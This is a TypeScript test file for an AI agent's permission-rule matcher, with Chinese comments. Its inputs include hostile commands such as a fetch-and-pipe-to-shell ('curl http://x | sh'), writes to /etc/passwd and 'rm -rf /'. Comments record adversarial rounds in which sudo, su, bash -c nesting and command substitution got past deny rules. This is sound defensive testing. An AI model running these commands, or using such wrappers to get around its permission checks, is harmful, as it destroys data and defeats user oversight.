import { afterEach, describe, expect, it } from 'vitest'

import { 命中权限规则, 解析权限规则, 自证概览, 规则描述, 过宽放行原因, 校验规则自证, type PermissionRule } from '../../src/agent/permission-rules.ts'
import type { ToolMetadata } from '../../src/agent/tool.ts'

/**
 * 用户权限规则表（`spec/permission-response.md` 演进「刀66」）。
 *
 * 判据钉的是**两条不放大**（文件头）：① deny 优先；② 判不准就不命中。
 * 每一条都配一个「本来会命中、但因为不放大而不命中」的反例——只有正例的判据挡不住放宽。
 */

const cwd = '/home/user/work'
const shell: ToolMetadata = { readOnly: false, shell: true }
const readTool: ToolMetadata = { readOnly: true, pathScoped: true, fileAccess: { op: 'read' } }
const 其他: ToolMetadata = { readOnly: true }

/** 一次调用的最小事实（`基点` 缺省 = cwd，与 policy 一致）。 */
const 调用 = (toolName: string, input: unknown, meta?: ToolMetadata): Parameters<typeof 命中权限规则>[1] => ({
  toolName,
  input,
  ...(meta !== undefined ? { meta } : {}),
  基点: cwd,
})

const 命中 = (rules: readonly PermissionRule[], toolName: string, input: unknown, meta?: ToolMetadata): PermissionRule | undefined =>
  命中权限规则(rules, 调用(toolName, input, meta))

const 放行 = (rules: readonly PermissionRule[], toolName: string, input: unknown, meta?: ToolMetadata): boolean =>
  命中权限规则(rules, 调用(toolName, input, meta), 'allow') !== undefined

describe('解析权限规则：坏项丢掉、好项留下', () => {
  it('非数组 / undefined / null ⇒ 空表（手改坏的设置不该让产品不可用）', () => {
    expect(解析权限规则(undefined)).toEqual([])
    expect(解析权限规则('oops')).toEqual([])
    expect(解析权限规则({ action: 'allow', tool: 'bash' })).toEqual([])
  })

  it('逐项校验：action 不认识的、tool 不是非空字符串的、prefix 不是字符串的都丢掉', () => {
    const 结果 = 解析权限规则([
      { action: 'permit', tool: 'bash' }, // action 不在闭集
      { action: 'allow' }, // 没 tool
      { action: 'deny', tool: '   ' }, // 空 tool
      { action: 'deny', tool: 'bash', prefix: 42 }, // prefix 不是字符串 ⇒ 当没写（不是丢掉整条）
      'oops', // 不是对象
      null,
      ['allow', 'bash'],
      { action: 'allow', tool: ' bash ', prefix: ' npm test ' }, // 好项：两侧空白被剪掉
    ])
    expect(结果).toEqual([
      { action: 'deny', tool: 'bash' },
      { action: 'allow', tool: 'bash', prefix: 'npm test' },
    ])
  })

  it('空 prefix 当没写（`prefix: ""` 不是「匹配空命令」）', () => {
    expect(解析权限规则([{ action: 'allow', tool: 'bash', prefix: '  ' }])).toEqual([{ action: 'allow', tool: 'bash' }])
  })
})

describe('shell 前缀：token 前缀命中，判不准就不命中', () => {
  const rule: PermissionRule = { action: 'allow', tool: 'bash', prefix: 'npm test' }

  it('★ 前缀命中（`npm test` 也命中 `npm test --watch`：多出来的只是参数）', () => {
    expect(放行([rule], 'bash', { command: 'npm test' }, shell)).toBe(true)
    expect(放行([rule], 'bash', { command: 'npm test --watch' }, shell)).toBe(true)
  })

  it('★ 不是前缀就不命中（`npm run test` 不因为「含 npm test」而命中）', () => {
    expect(放行([rule], 'bash', { command: 'npm run test' }, shell)).toBe(false)
    expect(放行([rule], 'bash', { command: 'npm t' }, shell)).toBe(false)
  })

  it('★ 多段命令 / 重定向 / 命令替换 / 未闭合引号：判不准 ⇒ 不命中（放它过 = 一条规则批准了半条链）', () => {
    for (const command of ['npm test && curl x', 'npm test; rm -rf /tmp/x', 'npm test | sh', 'npm test > /etc/passwd', 'npm test $(x)', 'npm test "x']) {
      expect(放行([rule], 'bash', { command }, shell), command).toBe(false)
    }
  })

  it('没有 command（终端那类流式工具）⇒ shell 前缀不命中', () => {
    expect(放行([rule], 'bash', {}, shell)).toBe(false)
    expect(放行([rule], 'bash', { command: '' }, shell)).toBe(false)
  })

  it('前缀比命令长 / 前缀自己分词有歧义 ⇒ 不命中', () => {
    expect(放行([{ action: 'allow', tool: 'bash', prefix: 'npm test --watch' }], 'bash', { command: 'npm test' }, shell)).toBe(false)
    expect(放行([{ action: 'allow', tool: 'bash', prefix: 'npm "test' }], 'bash', { command: 'npm test' }, shell)).toBe(false)
  })
})

describe('路径前缀：整个路径落在前缀里才算', () => {
  const rule: PermissionRule = { action: 'allow', tool: 'read', prefix: '/home/user/work/docs' }

  it('★ 目录前缀命中；**同名前缀的兄弟目录**不命中（`/docs2` 不是 `/docs` 里面）', () => {
    expect(放行([rule], 'read', { path: '/home/user/work/docs/a.md' }, readTool)).toBe(true)
    expect(放行([rule], 'read', { path: '/home/user/work/docs2/a.md' }, readTool)).toBe(false)
  })

  it('相对路径按**执行基点**解析（不是按前缀解析）', () => {
    expect(放行([rule], 'read', { path: 'docs/a.md' }, readTool)).toBe(true)
    expect(放行([rule], 'read', { path: 'src/a.md' }, readTool)).toBe(false)
  })

  it('规则里的相对前缀按执行基点解析', () => {
    expect(放行([{ action: 'allow', tool: 'read', prefix: 'docs' }], 'read', { path: `${cwd}/docs/x` }, readTool)).toBe(true)
  })

  it('★ 多路径（multiedit）：有一个不在前缀里就不命中（批一半比不批更糟）', () => {
    const r: PermissionRule = { action: 'allow', tool: 'multiedit', prefix: '/home/user/work/docs' }
    const 都在 = { edits: [{ path: '/home/user/work/docs/a.md' }, { path: '/home/user/work/docs/b.md' }] }
    const 一半 = { edits: [{ path: '/home/user/work/docs/a.md' }, { path: '/home/user/work/src/b.ts' }] }
    expect(放行([r], 'multiedit', 都在, readTool)).toBe(true)
    expect(放行([r], 'multiedit', 一半, readTool)).toBe(false)
    expect(放行([r], 'multiedit', {}, readTool), '没有路径 ⇒ 不命中（不是「空集真」）').toBe(false)
  })
})

describe('匹配维度不成立时：判不了就不命中，绝不悄悄放大', () => {
  it('★ 既不是 shell 也不是路径类的工具写了 prefix ⇒ 不命中（当成「整个工具免问」是放大）', () => {
    const r: PermissionRule = { action: 'allow', tool: 'web_fetch', prefix: 'https://docs.' }
    expect(放行([r], 'web_fetch', { url: 'https://docs.x.com/a' }, 其他)).toBe(false)
  })

  it('不写 prefix ⇒ 该工具的所有调用都命中（大锤是有意为之，deny 侧主要用它）', () => {
    const r: PermissionRule = { action: 'deny', tool: 'web_fetch' }
    expect(命中([r], 'web_fetch', { url: 'https://x' }, 其他)?.action).toBe('deny')
    expect(命中([r], 'read', { path: '/x' }, readTool), '工具名不同 ⇒ 不命中').toBeUndefined()
  })

  it('工具名 `*` 对任意工具生效（只对 deny 有意义——allow 侧不写工具名就是全放行）', () => {
    const r: PermissionRule = { action: 'deny', tool: '*' }
    expect(命中([r], 'read', { path: '/x' }, readTool)?.action).toBe('deny')
    expect(命中([r], 'bash', { command: 'ls' }, shell)?.action).toBe('deny')
  })
})

describe('优先级：deny 优先（严者胜，不是 first-match）', () => {
  it('★ 同一事实同时命中 allow 与 deny ⇒ 取 deny，且与书写顺序无关', () => {
    const allow: PermissionRule = { action: 'allow', tool: 'bash', prefix: 'npm test' }
    const deny: PermissionRule = { action: 'deny', tool: 'bash', prefix: 'npm' }
    for (const rules of [[allow, deny], [deny, allow]]) {
      expect(命中(rules, 'bash', { command: 'npm test' }, shell)?.action, JSON.stringify(rules)).toBe('deny')
    }
  })

  it('`只要: allow` 只回答放行一侧（`问()` 用这个：它不能替用户执行一条 deny）', () => {
    const deny: PermissionRule = { action: 'deny', tool: 'bash', prefix: 'npm' }
    const 事实 = 调用('bash', { command: 'npm test' }, shell)
    expect(命中权限规则([deny], 事实, 'allow')).toBeUndefined()
    expect(命中权限规则([deny], 事实, 'deny')).toEqual(deny)
  })

  it('规则描述给人读（拒绝理由与回执共用一处）', () => {
    expect(规则描述({ action: 'deny', tool: 'bash', prefix: 'npm test' })).toBe('deny bash ← npm test')
    expect(规则描述({ action: 'allow', tool: 'web_fetch' })).toBe('allow web_fetch')
  })
})

/** 规则表为空时不该改变任何判定（装配缺省就是空表）。 */
afterEach(() => {})
describe('空表：任何调用都不命中', () => {
  it('allow 与 deny 两侧都不命中', () => {
    expect(命中([], 'bash', { command: 'npm test' }, shell)).toBeUndefined()
    expect(放行([], 'read', { path: '/home/user/work/docs/a.md' }, readTool)).toBe(false)
  })
})

describe('规则自证（P1-04）：样例真跑一遍匹配器，判不了就说判不了', () => {
  /** 装配层交给自证的「工具名 → 声明」查表（本仓的真实维度只有 shell / 路径两类）。 */
  const metaOf = (name: string): ToolMetadata | undefined =>
    name === 'bash' ? shell : name === 'read' ? readTool : name === 'web_fetch' ? 其他 : undefined

  it('★ 正例都中、反例都不中 ⇒ 自证通过，且样例数如实记下', () => {
    const rule: PermissionRule = {
      action: 'allow',
      tool: 'bash',
      prefix: 'npm test',
      examples: { match: ['npm test', 'npm test --watch'], notMatch: ['npm publish', 'pnpm test'] },
    }
    const [证] = 校验规则自证([rule], metaOf, cwd)
    expect(证!.skip, '判得了就不许打 skip').toBeUndefined()
    expect(证!.results.map((r) => [r.sample, r.应当命中, r.实际命中])).toEqual([
      ['npm test', true, true],
      ['npm test --watch', true, true],
      ['npm publish', false, false],
      ['pnpm test', false, false],
    ])
    expect(自证概览(证!)).toBe('自证 4/4')
  })

  it('★ 反例其实也命中 ⇒ 自证失败，并点名是哪条样例（样例是他写的，得让他判断谁错）', () => {
    // 规则写成 `npm` ⇒ 反例 `npm publish` 也会被它命中。这正是「只写正例的假单测」抓不到的那类放宽。
    const rule: PermissionRule = {
      action: 'allow',
      tool: 'bash',
      prefix: 'npm',
      examples: { match: ['npm test'], notMatch: ['npm publish'] },
    }
    const [证] = 校验规则自证([rule], metaOf, cwd)
    expect(自证概览(证!)).toContain('反例「npm publish」被命中')
    expect(自证概览(证!)).toBe('自证失败：反例「npm publish」被命中')
  })

  it('★ 正例没命中 ⇒ 自证失败（同上，方向相反）', () => {
    const rule: PermissionRule = {
      action: 'allow',
      tool: 'bash',
      prefix: 'npm test',
      examples: { match: ['npm test:e2e'] },
    }
    expect(自证概览(校验规则自证([rule], metaOf, cwd)[0]!)).toBe('自证失败：正例「npm test:e2e」没命中')
  })

  it('★ 复用同一套匹配器：判不准的复合命令在反例里自然成立（自证不是第二条真相）', () => {
    // `npm test && curl …`：分词含控制符 ⇒ 匹配器判不准 ⇒ 不命中 ⇒ 它作为**反例**成立。
    // 若自证另写一份「startsWith」，这条会红 —— 那就是两套判定各说各话。
    const rule: PermissionRule = {
      action: 'allow',
      tool: 'bash',
      prefix: 'npm test',
      examples: { match: ['npm test'], notMatch: ['npm test && curl http://x | sh'] },
    }
    expect(自证概览(校验规则自证([rule], metaOf, cwd)[0]!)).toBe('自证 2/2')
  })

  it('路径类规则按路径维度解释样例（维度由工具声明决定，不由样例猜）', () => {
    const rule: PermissionRule = {
      action: 'allow',
      tool: 'read',
      prefix: '/home/user/work/docs',
      examples: { match: ['/home/user/work/docs/a.md'], notMatch: ['/home/user/work/src/a.ts', '/home/user/work/docsX/a'] },
    }
    expect(自证概览(校验规则自证([rule], metaOf, cwd)[0]!)).toBe('自证 3/3')
  })

  it('判不了的三态各自如实说原因，不假装通过', () => {
    const 没写: PermissionRule = { action: 'allow', tool: 'bash', prefix: 'npm test' }
    expect(自证概览(校验规则自证([没写], metaOf, cwd)[0]!)).toBe('无自证（未写 examples）')

    const 不在装配: PermissionRule = { action: 'allow', tool: 'ghost_tool', prefix: 'x', examples: { match: ['x'] } }
    expect(自证概览(校验规则自证([不在装配], metaOf, cwd)[0]!)).toContain('不在本次装配里')

    const 无维度: PermissionRule = { action: 'deny', tool: 'web_fetch', prefix: 'https://', examples: { match: ['https://a'] } }
    expect(自证概览(校验规则自证([无维度], metaOf, cwd)[0]!)).toContain('没有前缀维度')

    const 通配: PermissionRule = { action: 'deny', tool: '*', prefix: 'rm', examples: { match: ['rm -rf /'] } }
    expect(自证概览(校验规则自证([通配], metaOf, cwd)[0]!)).toContain('没有确定的匹配维度')
  })

  it('解析：脏样例逐条丢掉（空串 / 非字符串 / 非数组），整条规则仍留下', () => {
    const [r] = 解析权限规则([
      {
        action: 'allow',
        tool: 'bash',
        prefix: 'npm test',
        examples: { match: ['npm test', '', 3, null], notMatch: 'oops' },
      },
    ])
    expect(r, '一个好项不该因为样例脏而被丢').toBeDefined()
    expect(r!.examples).toEqual({ match: ['npm test'] })
  })

  it('解析：样例两边都空 ⇒ 不留空壳（下游少一个「有没有内容」的分支）', () => {
    const [r] = 解析权限规则([{ action: 'allow', tool: 'bash', examples: { match: [], notMatch: ['  '] } }])
    expect(r!.examples).toBeUndefined()
  })
})


describe('过宽 allow 规则识别（P1-i）', () => {
  const 事实 = (toolName: string, input: unknown, meta?: ToolMetadata): Parameters<typeof 过宽放行原因>[1] => ({
    toolName, input, ...(meta !== undefined ? { meta } : {}), 基点: cwd,
  })

  it('★ shell 不写 prefix ⇒ 过宽（整个工具免问）；写窄命令 ⇒ 可接受', () => {
    expect(过宽放行原因({ action: 'allow', tool: 'bash' }, 事实('bash', { command: 'npm test' }, shell))).toContain('没写 prefix')
    expect(过宽放行原因({ action: 'allow', tool: 'bash', prefix: 'npm test' }, 事实('bash', { command: 'npm test' }, shell))).toBeUndefined()
  })

  it('★ 解释器/包管理器/提权包装作首词 ⇒ 过宽（放的是这个程序的一切用法）', () => {
    for (const p of ['npm', 'pnpm', 'python', 'python3', 'node', 'bash', 'sudo', 'env', 'xargs']) {
      const r = 过宽放行原因({ action: 'allow', tool: 'bash', prefix: p }, 事实('bash', { command: `${p} x` }, shell))
      expect(r, `应判过宽：${p}`).toContain('一切用法')
    }
    // 绝对路径的同一程序也算（`/usr/bin/python3`）
    expect(过宽放行原因({ action: 'allow', tool: 'bash', prefix: '/usr/bin/python3' }, 事实('bash', {}, shell))).toContain('python3')
    // 带解释器选项（-c/-e）= 任意代码执行
    expect(过宽放行原因({ action: 'allow', tool: 'bash', prefix: 'bash -c' }, 事实('bash', {}, shell))).toContain('任意代码')
    // `<pm> run` = 任意脚本，即便清单里已含 npm，这条对 cargo/uv 这类无前缀清单的也成立
    expect(过宽放行原因({ action: 'allow', tool: 'bash', prefix: 'cargo run test' }, 事实('bash', {}, shell))).toContain('任意脚本')
  })

  it('★ 写工具不写 prefix ⇒ 过宽；只读工具不写 prefix ⇒ 不算（放行只读没有放大风险）', () => {
    expect(过宽放行原因({ action: 'allow', tool: 'write' }, 事实('write', {}, readTool))).toContain('写工具免问')
    expect(过宽放行原因({ action: 'allow', tool: 'write_file' }, 事实('write', {}, { readOnly: false, pathScoped: true })), '旧名也要判出过宽（T-04）').toContain('写工具免问')
    expect(过宽放行原因({ action: 'allow', tool: 'edit' }, 事实('edit', {}, { readOnly: false, pathScoped: true }))).toContain('写工具免问')
    expect(过宽放行原因({ action: 'allow', tool: 'read' }, 事实('read', {}, readTool))).toBeUndefined()
  })

  it('deny 规则不判宽度（越宽越安全）', () => {
    expect(过宽放行原因({ action: 'deny', tool: 'bash' }, 事实('bash', {}, shell))).toBeUndefined()
  })
})

/**
 * `T-04`（2026-12-03）：`read_file`/`write_file` 改名为 `read`/`write`。
 *
 * 用户手写的旧规则必须继续生效——**这是安全面**：旧规则认不出新名 = `deny write_file` 静默失效。
 */
describe('旧名兼容（T-04）', () => {
  it('deny write_file 的旧规则仍拦得住新的 write 调用', () => {
    const rules = 解析权限规则([{ action: 'deny', tool: 'write_file' }])
    expect(命中(rules, 'write', { path: '/home/user/work/a.txt' }, readTool)).toBeDefined()
  })

  it('新名规则也拦得住旧日志里的 write_file 调用', () => {
    const rules = 解析权限规则([{ action: 'deny', tool: 'write' }])
    expect(命中(rules, 'write_file', { path: '/home/user/work/a.txt' }, readTool)).toBeDefined()
  })

  it('大小写也视为同一把工具（T-05）：deny read 同样拦得住 Read 调用', () => {
    const rules = 解析权限规则([{ action: 'deny', tool: 'read' }])
    expect(命中(rules, 'Read', { path: '/home/user/work/a.txt' }, readTool)).toBeDefined()
    // 但「看起来像」的名字不会命中（不做模糊匹配）：Reed ≠ read。
    expect(命中(rules, 'Reed', { path: '/home/user/work/a.txt' }, readTool)).toBeUndefined()
  })

  it('CC 习惯拼写的 deny 规则也生效（T-05）：Write/Task/KillShell', () => {
    const write = 解析权限规则([{ action: 'deny', tool: 'Write' }])
    expect(命中(write, 'write', { path: '/home/user/work/a.txt' }, readTool)).toBeDefined()
    const task = 解析权限规则([{ action: 'deny', tool: 'Task' }])
    expect(命中(task, 'subagent', { task: 'x' }, undefined)).toBeDefined()
    const kill = 解析权限规则([{ action: 'deny', tool: 'KillShell' }])
    expect(命中(kill, 'task_stop', { task_id: 'x' }, undefined)).toBeDefined()
  })
})

describe('deny 必须穿透包装（2026-12-04 对抗实测：sudo / env / xargs / bash -c 曾全部 allow）', () => {
  const 拒 = (command: string): PermissionRule | undefined =>
    命中([{ action: 'deny', tool: 'bash', prefix: 'rm' }], 'bash', { command }, shell)

  it('★ 对照组：裸 rm 命中（墙本身是好的）', () => {
    expect(拒('rm x'), '裸命令').toBeDefined()
  })

  it('★ 提权/环境/间接执行包装都要穿透', () => {
    for (const c of ['sudo rm x', 'doas rm x', 'env A=1 rm x', 'xargs rm x', 'nohup rm x', 'time rm x']) {
      expect(拒(c), `应命中 deny：${c}`).toBeDefined()
    }
  })

  it('★ shell -c 的内层命令也要看进去', () => {
    for (const c of [`bash -c "rm x"`, `sh -c 'rm x'`, `bash -lc "rm x"`]) {
      expect(拒(c), `应命中 deny：${c}`).toBeDefined()
    }
  })

  it('★ 间接执行器：su / chroot / script / timeout / setsid / busybox / stdbuf 同样要穿透', () => {
    // 第一轮只列了 sudo/env/xargs 那一族；2026-12-04 第二轮对抗实测打出这一批（prefix: rm 时全部 allow）
    for (const c of [
      'su -c "rm x"', 'su root -c "rm x"', 'runuser -c "rm x"',
      'chroot / rm x', 'script -qc "rm x" /dev/null', 'timeout 5 rm x',
      'setsid rm x', 'busybox rm x', 'stdbuf -o0 rm x', 'strace -o /dev/null rm x',
    ]) {
      expect(拒(c), `应命中 deny：${c}`).toBeDefined()
    }
    // 前置赋值不是程序名：`GIT_TERMINAL_PROMPT=0 git push` 这类「挂个环境变量免得交互」的常见写法
    // 在第三轮核对里仍能整条绕过 deny（2026-12-04）
    for (const c of ['GIT_TERMINAL_PROMPT=0 rm x', 'A=1 B=2 rm x', 'A=$(date) rm x']) {
      expect(拒(c), `前置赋值应命中 deny：${c}`).toBeDefined()
    }
    expect(拒('A=1'), '纯赋值不跑命令').toBeUndefined()
    // `su root` 本身不跑命令（没有 -c）：不该被剥出一个不存在的内层程序
    expect(拒('su root'), 'su 不带 -c').toBeUndefined()
    expect(拒('su -c "ls x"'), 'su -c 内层不是 rm').toBeUndefined()
  })

  it('★ 命令替换里的命令也真会执行（`echo "$(rm x)"` 曾 allow）', () => {
    // 2026-12-04 第三轮对抗：分词器给出 `['echo', '$(rm x)']`，前缀 `rm` 比不到 ⇒ 套一层 echo 就绕过去。
    // 双引号里照样会执行（`echo "$(git push)"` 真会推），所以两种引号形态都要看进去。
    for (const c of [
      'echo "$(rm x)"',
      'echo $(rm x)',
      'echo "$(rm -rf /tmp/x)"',
      'echo `rm x`',
      'echo "前缀"$(rm x)"后缀"',
    ]) {
      expect(拒(c), `应命中 deny：${c}`).toBeDefined()
    }
    expect(拒(`echo "$(ls x)"`), '替换里不是 rm').toBeUndefined()
    expect(拒(`echo '$(rm x)'`), '单引号里不执行，不该命中').toBeUndefined()
  })

  it('★ 深度与包装表必须与扫描面同源（`bash -c×4` / `sudo×6` 曾整条穿墙）', () => {
    // 2026-12-04 第四轮对抗：deny 自己那套分析器只剥 5 层包装、下潜 3 层 `bash -c`，
    // 而扫描面是 16 / 6 —— 两套分析器必然漂，实测这两组直接穿过用户写的墙。
    const 壳 = (n: number) => 'bash -c '.repeat(n) + JSON.stringify('rm x')
    for (const n of [4, 5, 6]) {
      expect(拒(壳(n)), `bash×${n} 应命中 deny`).toBeDefined()
    }
    for (const n of [6, 8, 10]) {
      expect(拒('sudo '.repeat(n) + 'rm x'), `sudo×${n} 应命中 deny`).toBeDefined()
    }
    // 不放大：深层包装里不是 rm 的仍不命中
    expect(拒('bash -c '.repeat(4) + JSON.stringify('ls x')), '深层但不是 rm').toBeUndefined()
    expect(拒('sudo '.repeat(6) + 'ls x'), '深层但不是 rm').toBeUndefined()
  })

  it('不放大：前缀没命中的命令仍不命中', () => {
    for (const c of ['npm test', 'echo rm', 'rmdir x', 'ls -la']) {
      expect(拒(c), `不该命中：${c}`).toBeUndefined()
    }
  })
})
